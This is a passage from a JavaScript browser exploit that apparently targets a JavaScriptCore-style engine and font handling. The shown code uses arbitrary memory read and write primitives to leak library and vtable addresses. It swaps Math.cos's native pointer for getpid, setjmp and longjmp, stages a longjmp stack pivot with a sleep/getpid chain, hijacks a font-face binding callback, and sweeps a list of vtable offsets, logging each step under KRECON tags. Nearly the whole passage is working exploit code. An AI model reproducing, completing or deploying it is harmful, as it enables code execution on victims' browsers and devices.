                for (var fg4 = 0; fg4 < 4; fg4++) bView[4 + fg4] = (fTimeQ[1] >>> (8 * fg4)) & 255;
                fgOut = fgBuf.slice(0);
              } catch (fgErr) {
                fgThrown = 1;
              } finally {
                krBase(fgMemSlot);
                for (var fg5 = 0; fg5 < 4; fg5++) bView[fg5] = (fgMemQ[0] >>> (8 * fg5)) & 255;
                for (var fg6 = 0; fg6 < 4; fg6++) bView[4 + fg6] = (fgMemQ[1] >>> (8 * fg6)) & 255;
                fgArmed = 0;
              }
              var fgRbB = krR64(fgMemSlot, 0);
              var fgRestored = krEq(fgRbB, fgMemQ) ? 1 : 0;
              if (!fgRestored) return;
              var fgT1 = Math.floor(Date.now() / 1000);
              sb(
                'KRECON_GOT_HIJACK_POST',
                'restored=' + fgRestored + '|thrown=' + fgThrown + '|out=' + (fgOut ? 1 : 0),
              );
              if (fgOut) {
                var fgDv = new DataView(fgOut);
                var fgTsLo = fgDv.getUint32(0, true);
                var fgTsHi = fgDv.getUint32(4, true);
                var fgTsOk = fgTsHi === 0 && fgTsLo >= fgT0 - 5 && fgTsLo <= fgT1 + 5;
                if (fgTsOk) {
                  sb(
                    'KRECON_CALL_WIN',
                    'tag=gotmem|ts=' + hex32(fgTsHi) + ':' + hex32(fgTsLo) +
                      '|window=' + fgT0 + '..' + fgT1 + '|restored=' + fgRestored,
                  );
                } else {
                  sb(
                    'KRECON_GOT_SCAN',
                    'ts=' + hex32(fgTsHi) + ':' + hex32(fgTsLo) +
                      '|window=' + fgT0 + '..' + fgT1 + '|ts_ok=0|restored=' + fgRestored,
                  );
                }
              }
            } catch (eGot) {
              if (typeof fgArmed !== 'undefined' && fgArmed) return;
              sb(
                'KRECON_GOT_ERR',
                'name=' + encodeURIComponent(String((eGot && eGot.name) || '')) +
                  '|msg=' + encodeURIComponent(String((eGot && eGot.message) || '').slice(0, 120)),
              );
            }
            return;
          }
          if (window.RC.fastJsc) {
            try {
              function fjR64(addr, off) {
                var q = krR64(fSplit(addr + off), 0);
                return sr2AddrVal(q[0], q[1]);
              }
              function fjW64(addr, val) {
                krBase(fSplit(addr));
                var sp = fSplit(val);
                for (var fjw0 = 0; fjw0 < 4; fjw0++) bView[fjw0] = (sp[0] >>> (8 * fjw0)) & 255;
                for (var fjw1 = 0; fjw1 < 4; fjw1++) bView[4 + fjw1] = (sp[1] >>> (8 * fjw1)) & 255;
              }
              function fjW64Pair(addr, lo, hi) {
                var alo = (addr % 4294967296) >>> 0;
                var ahi = (addr / 4294967296) >>> 0;
                var idx = s3Put64(bVecAddr[0], bVecAddr[1], alo, ahi);
                if (idx < 0) return 0;
                bView[0] = lo & 255;
                bView[1] = (lo >>> 8) & 255;
                bView[2] = (lo >>> 16) & 255;
                bView[3] = (lo >>> 24) & 255;
                bView[4] = hi & 255;
                bView[5] = (hi >>> 8) & 255;
                bView[6] = (hi >>> 16) & 255;
                bView[7] = (hi >>> 24) & 255;
                return 1;
              }
              var fWkTag = 'off';
              sb('KRECON_JSC_WORKER', 'res=off');
              var fjLeaks = window.__rcFnLeaks || {};
              var fjNames = ['mainSin', 'mainCos'];
              var fjObj = {};
              for (var fi0 = 0; fi0 < fjNames.length; fi0++) {
                var fname = fjNames[fi0];
                var flk = fjLeaks[fname];
                if (!flk || (!flk[0] && !flk[1])) {
                  sb('KRECON_JSC_FN', 'name=' + fname + '|missing=1');
                  continue;
                }
                var fjf = sr2AddrVal(flk[0], flk[1]);
                if (!(fjf >= 0x1000000000 && fjf < 0x1004000000)) {
                  sb('KRECON_JSC_FN', 'name=' + fname + '|badptr=' + fHex64(fjf));
                  continue;
                }
                var fq10 = fjR64(fjf, 0x10);
                var fq18 = fjR64(fjf, 0x18);
                sb(
                  'KRECON_JSC_FN',
                  'name=' + fname +
                    '|jf=' + fHex64(fjf) +
                    '|q0=' + fHex64(fjR64(fjf, 0)) +
                    '|q8=' + fHex64(fjR64(fjf, 8)) +
                    '|q10=' + fHex64(fq10) +
                    '|q18=' + fHex64(fq18) +
                    '|q20=' + fHex64(fjR64(fjf, 0x20)) +
                    '|q28=' + fHex64(fjR64(fjf, 0x28)),
                );
                if (fq18 >= 0x1000000000 && fq18 < 0x1004000000 && fq18 % 8 === 0) {
                  sb(
                    'KRECON_JSC_NX',
                    'name=' + fname +
                      '|nx=' + fHex64(fq18) +
                      '|w08=' + fHex64(fjR64(fq18, 8)) +
                      '|w10=' + fHex64(fjR64(fq18, 0x10)) +
                      '|w18=' + fHex64(fjR64(fq18, 0x18)) +
                      '|w20=' + fHex64(fjR64(fq18, 0x20)) +
                      '|w28=' + fHex64(fjR64(fq18, 0x28)) +
                      '|w30=' + fHex64(fjR64(fq18, 0x30)) +
                      '|w38=' + fHex64(fjR64(fq18, 0x38)) +
                      '|w40=' + fHex64(fjR64(fq18, 0x40)),
                  );
                  fjObj[fname] = { jf: fjf, nx: fq18, w10: fq10 };
                }
              }
              if (fjObj.mainSin && fjObj.mainCos && fjObj.mainSin.nx !== fjObj.mainCos.nx) {
                var fSinMf = fjR64(fjObj.mainSin.nx, 0x28);
                var fCosMf = fjR64(fjObj.mainCos.nx, 0x28);
                var fPreCos = 999;
                try { fPreCos = Math.cos(0); } catch (ePre) {}
                sb(
                  'KRECON_JSC_SWAP_PRE',
                  'sinNx=' + fHex64(fjObj.mainSin.nx) +
                    '|cosNx=' + fHex64(fjObj.mainCos.nx) +
                    '|sinMf=' + fHex64(fSinMf) +
                    '|cosMf=' + fHex64(fCosMf) +
                    '|pre=' + String(fPreCos),
                );
                fjW64(fjObj.mainCos.nx + 0x28, fSinMf);
                var fPostCos = 999;
                var fSwErr = '';
                try { fPostCos = Math.cos(0); } catch (eSw) { fSwErr = String((eSw && eSw.message) || eSw).slice(0, 60); }
                sb(
                  'KRECON_JSC_SWAP_POST',
                  'pre=' + String(fPreCos) +
                    '|post=' + String(fPostCos) +
                    '|ok=' + (fPreCos === 1 && fPostCos === 0 ? 1 : 0) +
                    (fSwErr ? '|err=' + encodeURIComponent(fSwErr) : ''),
                );
                fjW64(fjObj.mainCos.nx + 0x28, fCosMf);
                var fRestCos = 999;
                try { fRestCos = Math.cos(0); } catch (eRes) {}
                sb('KRECON_JSC_SWAP_RESTORE', 'val=' + String(fRestCos) + '|ok=' + (fRestCos === 1 ? 1 : 0));
              } else {
                sb('KRECON_JSC_SWAP_SKIP', 'reason=shape');
              }
              if (fjObj.mainCos) {
                var fPidOld = fjR64(fjObj.mainCos.nx, 0x28);
                sb('KRECON_JSC_PID_PRE', 'target=' + fHex64(fGetpidVal) + '|old=' + fHex64(fPidOld));
                fjW64(fjObj.mainCos.nx + 0x28, fGetpidVal);
                var fPidErr = '';
                try { Math.cos(0); } catch (ePid) { fPidErr = String((ePid && ePid.message) || ePid).slice(0, 60); }
                sb('KRECON_JSC_PID_POST', 'surv=1' + (fPidErr ? '|err=' + encodeURIComponent(fPidErr) : ''));
                fjW64(fjObj.mainCos.nx + 0x28, fPidOld);
                sb('KRECON_JSC_PID_RESTORE', 'old=' + fHex64(fjR64(fjObj.mainCos.nx, 0x28)));
              }
              if (fjObj.mainCos) {
                var fGo = fjObj.mainCos.w10;
                var fLjQ = krR64(addWords(fGotBase[0], fGotBase[1], 663 * 8), 0);
                var fLjVal = sr2AddrVal(fLjQ[0], fLjQ[1]);
                var fSjQ = krR64(addWords(fGotBase[0], fGotBase[1], 668 * 8), 0);
                var fSjVal = sr2AddrVal(fSjQ[0], fSjQ[1]);
                var fSleepQ = krR64(addWords(fGotBase[0], fGotBase[1], 392 * 8), 0);
                var fSleepVal = sr2AddrVal(fSleepQ[0], fSleepQ[1]);
                var fLJS0 = sr2AddrVal(s0.baseLo, s0.baseHi);
                var fIfCos = fjObj.mainCos;
                var fIfCosMf = fjR64(fIfCos.nx, 0x28);
                var fIfCosAddr = fIfCos.nx + 0x28;
                var fCallFn = Math.cos;
                function fjDoNatCall() {
                  return fCallFn(0);
                }
                var fAliasVal = -1;
                try {
                  fAliasVal = fjDoNatCall();
                } catch (eAlias) {}
                sb('KRECON_JSC_ALIAS', 'v=' + fAliasVal + '|ok=' + (fAliasVal === 1 ? 1 : 0));
                sb(
                  'KRECON_JSC_GO_META',
                  'go=' + fHex64(fGo) +
                    '|mainCosNx=' + fHex64(fjObj.mainCos.nx) +
                    '|time=' + fHex64(fTimeVal) +
                    '|setjmp=' + fHex64(fSjVal) +
                    '|longjmp=' + fHex64(fLjVal) +
                    '|sleep=' + fHex64(fSleepVal) +
                    '|s0=' + fHex64(fLJS0),
                );
                var fDumpLo = new Uint32Array(256);
                var fDumpHi = new Uint32Array(256);
                for (var fd = 0; fd < 256; fd++) {
                  var fda = fGo + fd * 8;
                  var fdlo = (fda % 4294967296) >>> 0;
                  var fdhi = (fda / 4294967296) >>> 0;
                  var fdi = s3Put64(bVecAddr[0], bVecAddr[1], fdlo, fdhi);
                  if (fdi >= 0) {
                    fDumpLo[fd] = (bView[0] | (bView[1] << 8) | (bView[2] << 16) | (bView[3] << 24)) >>> 0;
                    fDumpHi[fd] = (bView[4] | (bView[5] << 8) | (bView[6] << 16) | (bView[7] << 24)) >>> 0;
                  }
                }
                for (var fc = 0; fc < 8; fc++) {
                  var fparts = [];
                  for (var fq = 0; fq < 32; fq++) {
                    var didx = fc * 32 + fq;
                    fparts.push(hex32(fDumpLo[didx]) + ':' + hex32(fDumpHi[didx]));
                  }
                  sb('KRECON_GO_DUMP_' + fc, fparts.join(','));
                }
                var fCellBase = fGo - (fGo % 0x8000000);
                var fBases = {};
                var fBaseEx = {};
                for (var fq2 = 0; fq2 < 256; fq2++) {
                  var flo = fDumpLo[fq2] >>> 0;
                  var fhi = fDumpHi[fq2] >>> 0;
                  if (fhi === 0 || fhi >= 0x8000) continue;
                  var fval = fhi * 4294967296 + flo;
                  if (fval < 0x100000000 || fval >= 0x800000000000) continue;
                  if (fval % 8 !== 0) continue;
                  var frem = fval % 0x8000000;
                  var fbase = fval - frem;
                  if (fbase === 0 || fbase === fCellBase) continue;
                  if (fbase >= 0x800000000 && fbase < 0xa00000000) continue;
                  var fkey = '' + fbase;
                  if (!fBases[fkey]) {
                    fBases[fkey] = 1;
                    fBaseEx[fkey] = fval;
                  } else fBases[fkey] = fBases[fkey] + 1;
                }
                var fBestBase = 0;
                var fBestCnt = 0;
                var fSecBase = 0;
                var fSecCnt = 0;
                for (var fk in fBases) {
                  if (!Object.prototype.hasOwnProperty.call(fBases, fk)) continue;
                  var fcnt = fBases[fk];
                  var fbv = Number(fk);
                  if (fcnt > fBestCnt) {
                    fSecBase = fBestBase;
                    fSecCnt = fBestCnt;
                    fBestBase = fbv;
                    fBestCnt = fcnt;
                  } else if (fcnt > fSecCnt) {
                    fSecBase = fbv;
                    fSecCnt = fcnt;
                  }
                }
                var fCellHdr = krR64(fSplit(fjObj.mainCos.jf), 0);
                var fStructOff = (fCellHdr[0] & 0x7ffffff) >>> 0;
                var fBestEx = fBaseEx['' + fBestBase];
                sb(
                  'KRECON_GO_SCAN',
                  'cellBase=' + fHex64(fCellBase) +
                    '|structOff=0x' + fStructOff.toString(16) +
                    '|best=' + fHex64(fBestBase) +
                    '|cnt=' + fBestCnt +
                    '|ex=' + (fBestEx ? fHex64(fBestEx) : '0') +
                    '|sec=' + fHex64(fSecBase) +
                    '|scnt=' + fSecCnt +
                    '|nb=' + Object.keys(fBases).length,
                );
                var fStructFound = 0;
                var fStructAddr = 0;
                var fMgoOff = -1;
                if (fBestCnt >= 3) {
                  fStructAddr = fBestBase + fStructOff;
                  var fStLo = new Uint32Array(32);
                  var fStHi = new Uint32Array(32);
                  for (var fsi = 0; fsi < 32; fsi++) {
                    var fsq = krR64(fSplit(fStructAddr + fsi * 8), 0);
                    fStLo[fsi] = fsq[0] >>> 0;
                    fStHi[fsi] = fsq[1] >>> 0;
                  }
                  var fStParts = [];
                  for (var fsi2 = 0; fsi2 < 32; fsi2++) {
                    fStParts.push(hex32(fStLo[fsi2]) + ':' + hex32(fStHi[fsi2]));
                  }
                  sb('KRECON_STRUCT_DUMP', fStParts.join(','));
                  var fGoLo = (fGo % 4294967296) >>> 0;
                  var fGoHi = (fGo / 4294967296) >>> 0;
                  for (var fsi3 = 0; fsi3 < 32; fsi3++) {
                    if (fStLo[fsi3] === fGoLo && fStHi[fsi3] === fGoHi) {
                      fMgoOff = fsi3 * 8;
                      break;
                    }
                  }
                  if (fMgoOff >= 0) fStructFound = 1;
                }
                sb(
                  'KRECON_STRUCT',
                  'found=' + fStructFound +
                    '|addr=' + fHex64(fStructAddr) +
                    '|mgoff=' + fMgoOff +
                    '|bestcnt=' + fBestCnt,
                );
                if (fStructFound === 1) {
                  var fScratch = fLJS0 + 0x100;
                  var fScrOk =
                    fScratch % 16 === 0 &&
                    fSjVal >= 0x800000000 && fSjVal < 0x900000000 &&
                    fLjVal >= 0x800000000 && fLjVal < 0x900000000 &&
                    fSleepVal >= 0x800000000 && fSleepVal < 0x900000000 &&
                    fLJS0 >= 0x1000000000 && fLJS0 < 0x1004000000;
                  sb(
                    'KRECON_SCRATCH_PRE',
                    'ok=' + (fScrOk ? 1 : 0) +
                      '|scratch=' + fHex64(fScratch) +
                      '|st=' + fHex64(fStructAddr) +
                      '|mgoff=' + fMgoOff +
                      '|setjmp=' + fHex64(fSjVal) +
                      '|longjmp=' + fHex64(fLjVal),
                  );
                  if (fScrOk) {
                    fjW64(fIfCosAddr, fSjVal);
                    var fScratchLo = (fScratch % 4294967296) >>> 0;
                    var fScratchHi = (fScratch / 4294967296) >>> 0;
                    fjW64Pair(fStructAddr + fMgoOff, fScratchLo, fScratchHi);
                    var fSjThrown = 0;
                    try {
                      fjDoNatCall();
                    } catch (eSj) {
                      fSjThrown = 1;
                    }
                    fjW64Pair(fStructAddr + fMgoOff, fGoLo, fGoHi);
                    fjW64(fIfCosAddr, fIfCosMf);
                    var fCapLo = new Uint32Array(32);
                    var fCapHi = new Uint32Array(32);
                    for (var fs1 = 0; fs1 < 32; fs1++) {
                      var fsq1 = krR64(fSplit(fScratch + fs1 * 8), 0);
                      fCapLo[fs1] = fsq1[0] >>> 0;
                      fCapHi[fs1] = fsq1[1] >>> 0;
                    }
                    var fCapParts0 = [];
                    var fCapParts1 = [];
                    for (var fs2 = 0; fs2 < 16; fs2++) {
                      fCapParts0.push(hex32(fCapLo[fs2]) + ':' + hex32(fCapHi[fs2]));
                      fCapParts1.push(hex32(fCapLo[fs2 + 16]) + ':' + hex32(fCapHi[fs2 + 16]));
                    }
                    sb(
                      'KRECON_SCRATCH_POST_0',
                      'surv=1|thrown=' + fSjThrown + '|' + fCapParts0.join(','),
                    );
                    sb('KRECON_SCRATCH_POST_1', fCapParts1.join(','));
                    var fCapRip = fCapHi[0] * 4294967296 + fCapLo[0];
                    var fCapRsp = fCapHi[2] * 4294967296 + fCapLo[2];
                    var fCapCw = fCapHi[8] * 4294967296 + fCapLo[8];
                    var fLJRsp = fLJS0 + 0x300;
                    var fLJOk =
                      fCapRip >= 0x800000000 && fCapRip < 0x900000000 &&
                      fCapRsp >= 0x100000000 && fCapRsp < 0x10000000000 &&
                      !(fCapRsp >= 0x1000000000 && fCapRsp < 0x1004000000) &&
                      !(fCapRsp >= 0x800000000 && fCapRsp < 0x900000000) &&
                      fCapCw % 65536 === 0x037f &&
                      fLjVal >= 0x800000000 && fLjVal < 0x900000000 &&
                      fSleepVal >= 0x800000000 && fSleepVal < 0x900000000 &&
                      fLJS0 >= 0x1000000000 && fLJS0 < 0x1004000000 && fLJS0 % 16 === 0;
                    sb(
                      'KRECON_SCRATCH_LAYOUT',
                      'ok=' + (fLJOk ? 1 : 0) +
                        '|rip=' + fHex64(fCapRip) +
                        '|rsp=' + fHex64(fCapRsp) +
                        '|cw=' + fHex64(fCapCw),
                    );
                    if (fLJOk) {
                      for (var fls = 0; fls < 10; fls++) {
                        fjW64(fLJRsp + fls * 8, fls % 2 === 0 ? fSleepVal : fGetpidVal);
                      }
                      try {
                        document.body.style.background = '#173817';
                        document.title = 'RC-ARMED';
                      } catch (eBg) {}
                      sb(
                        'KRECON_SCRATCH_LJ_ARMED',
                        'ok=1|scratch=' + fHex64(fScratch) +
                          '|rip=' + fHex64(fGetpidVal) +
                          '|rsp=' + fHex64(fLJRsp) +
                          '|chain0=' + fHex64(fSleepVal) +
                          '|longjmp=' + fHex64(fLjVal),
                      );
                      setTimeout(function () {
                        sb(
                          'KRECON_SCRATCH_LJ_PRE',
                          'rip=' + fHex64(fGetpidVal) +
                            '|rsp=' + fHex64(fLJRsp) +
                            '|scratch=' + fHex64(fScratch),
                        );
                        fjW64(fScratch + 0x10, fLJRsp);
                        fjW64(fScratch, fGetpidVal);
                        fjW64(fIfCosAddr, fLjVal);
                        fjW64Pair(fStructAddr + fMgoOff, fScratchLo, fScratchHi);
                        var fLjThrown = 0;
                        try {
                          fjDoNatCall();
                        } catch (eLj) {
                          fLjThrown = 1;
                        }
                        fjW64Pair(fStructAddr + fMgoOff, fGoLo, fGoHi);
                        fjW64(fIfCosAddr, fIfCosMf);
                        sb('KRECON_SCRATCH_LJ_RETURNED', 'thrown=' + fLjThrown);
                      }, 1200);
                    }
                  }
                }
              }
            } catch (eJsc) {
              sb(
                'KRECON_JSC_ERR',
                'name=' + encodeURIComponent(String((eJsc && eJsc.name) || '')) +
                  '|msg=' + encodeURIComponent(String((eJsc && eJsc.message) || '').slice(0, 120)),
              );
            }
            return;
          }
          var fPropsQ = krR64(fFace, 8);
          var fPropsVal = sr2AddrVal(fPropsQ[0], fPropsQ[1]);
          var fPropTag = krR32(fFace, 0x10);
          var fFaceVal = sr2AddrVal(fFace[0], fFace[1]);
          var fS0Val = sr2AddrVal(s0.baseLo, s0.baseHi);
          var fCallVal = fS0Val + 0x180;
          var fArgVal = fS0Val + 0x280;
          var fExtWeakVal = fS0Val + 0x100;
          var fExtObsVal = fS0Val + 0x120;
          var fTargetFaceJS = null;
          try {
            var fKeep = window.__rcKeep || [];
            for (var fki = 0; fki < fKeep.length; fki++) {
              try {
                if (fKeep[fki] && String(fKeep[fki].family) === 'RCS3Fam') {
                  fTargetFaceJS = fKeep[fki];
                  break;
                }
              } catch (eKk) {}
            }
          } catch (eKeep) {}
          if (!fTargetFaceJS) {
            try {
              var fIt = document.fonts[Symbol.iterator]();
              for (var fst = fIt.next(); !fst.done; fst = fIt.next()) {
                try {
                  if (fst.value && String(fst.value.family) === 'RCS3Fam') fTargetFaceJS = fst.value;
                } catch (eFam) {}
              }
            } catch (eIt) {}
          }
          if (!fTargetFaceJS) {
            sb('KRECON_FAST_ERR', 'reason=tface');
            return;
          }
          if (window.RC.fastBind) {
            try {
              sb(
                'KRECON_BIND_META',
                'mod=' + fHex64(fModVal) +
                  '|time=' + fHex64(fTimeVal) +
                  '|face=' + krHex(fFace) +
                  '|s0=' + fHex64(fS0Val) +
                  '|call=' + fHex64(fCallVal) +
                  '|arg=' + fHex64(fArgVal),
              );
              var fbFaceDump = [];
              for (var fbq = 0x80; fbq <= 0xb8; fbq += 8) {
                fbFaceDump.push('0x' + fbq.toString(16) + '=' + fHex64(fRead64(fFace, fbq)));
              }
              sb('KRECON_BIND_FACE', fbFaceDump.join(','));
              var fTimerVt = fRead64(fFace, 0x90);
              sb('KRECON_BIND_TIMER', 'vt=' + fHex64(fTimerVt) + '|want=' + fHex64(fModVal + 0x324e328));
              var fbWrapVal = 0;
              var fbWrapOff = -1;
              var fbPtrs = [];
              for (var fbq2 = 0x90; fbq2 <= 0xb8; fbq2 += 8) {
                var fbCand = fRead64(fFace, fbq2);
                if (!(fbCand >= 0x1000000000 && fbCand < 0x1003000000 && fbCand % 8 === 0)) continue;
                var fbCandVt = fRead64(fSplit(fbCand), 0);
                fbPtrs.push('0x' + fbq2.toString(16) + '->' + fHex64(fbCand) + ':vt=' + fHex64(fbCandVt));
                if (fbCandVt >= fModVal + 0x313a030 && fbCandVt <= fModVal + 0x314f830) {
                  fbWrapVal = fbCand;
                  fbWrapOff = fbq2;
                }
              }
              sb('KRECON_BIND_PTRS', fbPtrs.join(','));
              if (!fbWrapVal) {
                sb('KRECON_BIND_SKIP', 'reason=no_wrap');
                return;
              }
              var fbWords = [];
              for (var fbw = 0; fbw <= 0x28; fbw += 8) fbWords.push(fRead64(fSplit(fbWrapVal), fbw));
              var fbWordsS = [];
              for (var fbwi = 0; fbwi < fbWords.length; fbwi++) {
                fbWordsS.push('0x' + (fbwi * 8).toString(16) + '=' + fHex64(fbWords[fbwi]));
              }
              sb(
                'KRECON_BIND_WRAP',
                'obj=' + fHex64(fbWrapVal) +
                  '|fo=0x' + fbWrapOff.toString(16) +
                  '|vt=' + fHex64(fbWords[0]) +
                  '|' + fbWordsS.join(','),
              );
              var fbFnIdx = -1;
              var fbObjIdx = -1;
              var fbFnOrig = 0;
              for (var fbwi2 = 1; fbwi2 < fbWords.length; fbwi2++) {
                var fbwv = fbWords[fbwi2];
                if (fbwv === fFaceVal && fbObjIdx < 0) fbObjIdx = fbwi2;
                if (
                  fbFnIdx < 0 &&
                  fbwv >= fModVal + 0x1000 &&
                  fbwv < fModVal + 0x2d00000 &&
                  fbwv % 2 === 0
                ) {
                  fbFnIdx = fbwi2;
                  fbFnOrig = fbwv;
                }
              }
              sb(
                'KRECON_BIND_SHAPE',
                'fnIdx=' + fbFnIdx +
                  '|fnOrig=' + fHex64(fbFnOrig) +
                  '|objIdx=' + fbObjIdx +
                  '|objWant=' + fHex64(fFaceVal),
              );
              if (fbFnIdx < 0 || fbObjIdx < 0) {
                sb('KRECON_BIND_SKIP', 'reason=shape');
                return;
              }
              var fbBuf = new Uint8Array(0x30);
              krBase(fSplit(fbWrapVal));
              for (var fbb = 0; fbb < 0x30; fbb++) fbBuf[fbb] = bView[fbb] & 255;
              function fbInstall(fnVal) {
                var b = new Uint8Array(0x30);
                for (var bi = 0; bi < 0x30; bi++) b[bi] = fbBuf[bi];
                fPut64(b, fbFnIdx * 8, fnVal);
                fPut64(b, fbObjIdx * 8, fArgVal);
                for (var fbz = 0; fbz < 0xd0; fbz++) winView[0x280 + fbz] = 0;
                for (var fbz2 = 0; fbz2 < 0x100; fbz2++) winView[0x180 + fbz2] = 0;
                for (var fbc = 0; fbc < 0x30; fbc++) winView[0x180 + fbc] = b[fbc];
                fwPut64(0x100, 0x100);
                fwPut64(0x108, fExtObsVal);
                fwPut64(0x120, fExtWeakVal);
                fwPut64(0x128, fCallVal);
                var fkg = new Array(192);
                for (var fkgi = 0; fkgi < 192; fkgi++) fkg[fkgi] = 0;
                fPut32(fkg, 0, 0x100);
                fPut64(fkg, 8, fPropsVal);
                fPut64(fkg, 16, fPropTag);
                fPut64(fkg, 0x18, fModVal + 0x324d908);
                fPut64(fkg, 0x28, 0x100);
                fPut32(fkg, 0x30, 1);
                fPut32(fkg, 0x34, 0);
                fPut32(fkg, 0x38, 1);
                fPut64(fkg, 0x3c, fFaceVal + 0x80);
                fPut64(fkg, 0x50, 0);
                fPut64(fkg, 0x58, fFaceVal + 0x3c);
                fPut32(fkg, 0x60, 0);
                fPut32(fkg, 0x64, 512);
                fPut64(fkg, 0x70, fFaceVal + 0xa8);
                fPut32(fkg, 0x78, 0);
                fPut32(fkg, 0x7c, 512);
                fPut64(fkg, 0x80, 0x100);
                fPut64(fkg, 0x88, fFaceVal + 0x18);
                fPut32(fkg, 0x98, 0);
                fPut32(fkg, 0x9c, 1);
                fPut32(fkg, 0xa0, 0);
                fPut32(fkg, 0xa4, 1);
                fPut64(fkg, 0xa8, fExtWeakVal);
                krBase(fFace);
                for (var fkgw = 0; fkgw < 192; fkgw++) bView[fkgw] = fkg[fkgw];
              }
              function fbRun(tag, fnVal, range) {
                fbInstall(fnVal);
                sb(
                  'KRECON_BIND_' + tag + '_PRE',
                  'vt=' + fHex64(fbWords[0]) +
                    '|fnSlot=0x' + (fbFnIdx * 8).toString(16) +
                    '|objSlot=0x' + (fbObjIdx * 8).toString(16) +
                    '|tgt=' + fHex64(fnVal) +
                    '|arg=' + fHex64(fArgVal),
                );
                var ok = 1;
                var err = '';
                try {
                  fTargetFaceJS.unicodeRange = range;
                } catch (eBindTrig) {
                  ok = 0;
                  err =
                    encodeURIComponent(String((eBindTrig && eBindTrig.name) || eBindTrig)) +
                    '|' +
                    encodeURIComponent(String((eBindTrig && eBindTrig.message) || '').slice(0, 80));
                }
                var tsOff = -1;
                var tsLo = 0;
                for (var fbt = 0; fbt < 0x350; fbt += 8) {
                  var fbtLo = (
                    winView[fbt] | (winView[fbt + 1] << 8) | (winView[fbt + 2] << 16) | (winView[fbt + 3] << 24)
                  ) >>> 0;
                  var fbtHi = (
                    winView[fbt + 4] | (winView[fbt + 5] << 8) | (winView[fbt + 6] << 16) | (winView[fbt + 7] << 24)
                  ) >>> 0;
                  if (fbtHi === 0 && fbtLo > 0x3b9aca00) {
                    tsOff = fbt;
                    tsLo = fbtLo;
                    break;
                  }
                }
                var resLo = (
                  winView[0x280] | (winView[0x281] << 8) | (winView[0x282] << 16) | (winView[0x283] << 24)
                ) >>> 0;
                var resHi = (
                  winView[0x284] | (winView[0x285] << 8) | (winView[0x286] << 16) | (winView[0x287] << 24)
                ) >>> 0;
                sb(
                  'KRECON_BIND_' + tag + '_POST',
                  'ok=' + ok +
                    (err ? '|err=' + err : '') +
                    '|ts=' + (tsOff >= 0 ? '0x' + tsOff.toString(16) + ':' + hex32(tsLo) : 'none') +
                    '|res=' + hex32(resLo) + ':' + hex32(resHi),
                );
                return { ok: ok, tsOff: tsOff, tsLo: tsLo, resLo: resLo, resHi: resHi };
              }
              var fbVtDump = [];
              for (var fbv = 0; fbv < 0x80; fbv += 8) {
                fbVtDump.push('+' + fbv.toString(16) + '=' + fHex64(fRead64(fSplit(fbWords[0]), fbv)));
              }
              sb('KRECON_BIND_VT', fbVtDump.join(','));
              fbRun('RET', fModVal + 0x1750, 'U+E000-E07F');
              var fbTime = fbRun('TIME', fTimeVal, 'U+E080-E0FF');
              if (fbTime.tsOff >= 0) {
                sb(
                  'KRECON_CALL_WIN',
                  'pr=0|pvt=' + fHex64(fbWords[0]) +
                    '|pok=1|pd=|pts=0x' + fbTime.tsOff.toString(16) + ':' + hex32(fbTime.tsLo) +
                    '|pres=' + hex32(fbTime.resLo) + ':' + hex32(fbTime.resHi) +
                    '|tag=bindwin',
                );
              }
            } catch (eBind) {
              sb(
                'KRECON_BIND_ERR',
                'name=' + encodeURIComponent(String((eBind && eBind.name) || '')) +
                  '|msg=' + encodeURIComponent(String((eBind && eBind.message) || '').slice(0, 120)),
              );
            }
            return;
          }
          var fSpecs = [];
          function fAddSpec(vt, opt) {
            opt = opt || {};
            fSpecs.push({
              vt: vt,
              rev: opt.rev ? 1 : 0,
              fill: opt.fill ? 1 : 0,
              fillArg: opt.fillArg ? 1 : 0,
              argMode: opt.argMode || 0,
              target: opt.target || fTimeVal,
              tag: opt.tag || '',
            });
          }
          var fSweepVts = '31453b0,3145430,3145470,31454b0,31454f0,3145530,3145d70,31457b0,3145db0,3145df0,3145e30,3145e70,3145eb0,3145f70,3145fb0,3145ff0,3146030,3146070,3148730,3140a70,3140930,3140830,31407f0,31407b0,3140570,314e730,31405f0,3140030,313fa70,313fa30,313f970,313efb0,3146130,3146170,3146270,31462b0,3146330,3146370,3146430,3146470,31464b0,3146530,3146670,31467b0,3146af0,3146c30,3146cf0,3146d70,3146e30,3146ef0,3146f30,3146f70,3146fb0,3146ff0,3147070,31470f0,31471b0,31471f0,3147230,3147370,31473b0,31473f0,3147430,3147470,31474b0,31474f0,3147530,3147570,31475b0,31475f0,3147630,3147670,3143eb0,31476b0,31476f0,3147730,3147770,31477f0,3147930,3147970,3148a30,31493b0,31495f0,31496b0,3149770,3149bf0,3149c30,3149d70,3149df0,3149ef0,3149f70,3149fb0,3149ff0,314a0b0,314a0f0,314a130,314a170,314a370,314a6f0,314a7b0,314a8b0,314a8f0,314ab30,314ab70,314af70,314b1b0,314b1f0,314b230,314b270,314b2b0,314b370,314b3b0,314b3f0,314b430,314b570,314b5b0,314b5f0,314b730,314b770,314b7f0,314b930,314b970,314b9b0,314b9f0,314ba30,314ba70,313f9f0,314bdb0,314beb0,314bef0,314bf30,314c070,314c130,314c170,314c2f0,314c330,314c3f0,314c470,314c4f0,314c530,313eff0,314c570,314c5b0,314c5f0,314c630,314c670,314c6b0,314c6f0,314c730,314c770,314c7b0,314c830,314c8b0,314c970,314c9b0,314c9f0,313eb30,314ca30,314cab0,314cb30,314cb70,314cbf0,314cc30,314ccb0,314ccf0,314cdb0,314cdf0,314ce30,314ce70,314ceb0,314cef0,314cf70,314cfb0,314cff0,314d030,314d0f0,314d130,314d1f0,314d3f0,314d430,313e0f0,314d470,314d4b0,314d4f0,313e030,313dfb0,314d5b0,314d7b0,314d7f0,314d870,314d8b0,314d8f0,314d930,314d970,314d9b0,314d9f0,314da30,314da70,314dbb0,314dc30,314dd30,314dd70,314ddb0,314de70,314def0,314df70,314dfb0,314e030,314e130,314e1b0,314e230,314e2b0,314e2f0,314e330,314e370,314e3b0,314e3f0,314e430,314e470,314e770,314e870,314eab0,314eb70,314ebb0,314ebf0,314ec30,314ec70,314ecb0,314ecf0,314ed30,314ee30,314ee70,314eeb0,314ef30,314eff0,314f070,314f0b0,314f130,314f430,314f5b0,314f630,313beb0,313be70,314f6f0,314f7b0,314f7f0,313bd30,314f830,313bcb0,313bbb0,313bb70,313bb30,313bab0,313ba70,313a930,313a7f0,313a7b0';
          var fLeadSpecs2 = [];
          if (window.RC.fastSweep) {
            var fsv = fSweepVts.split(',');
            for (var fsvi = 0; fsvi < fsv.length; fsvi++) fLeadSpecs2.push({ vt: parseInt(fsv[fsvi], 16), rev: 0 });
          } else if (window.RC.fastOut) {
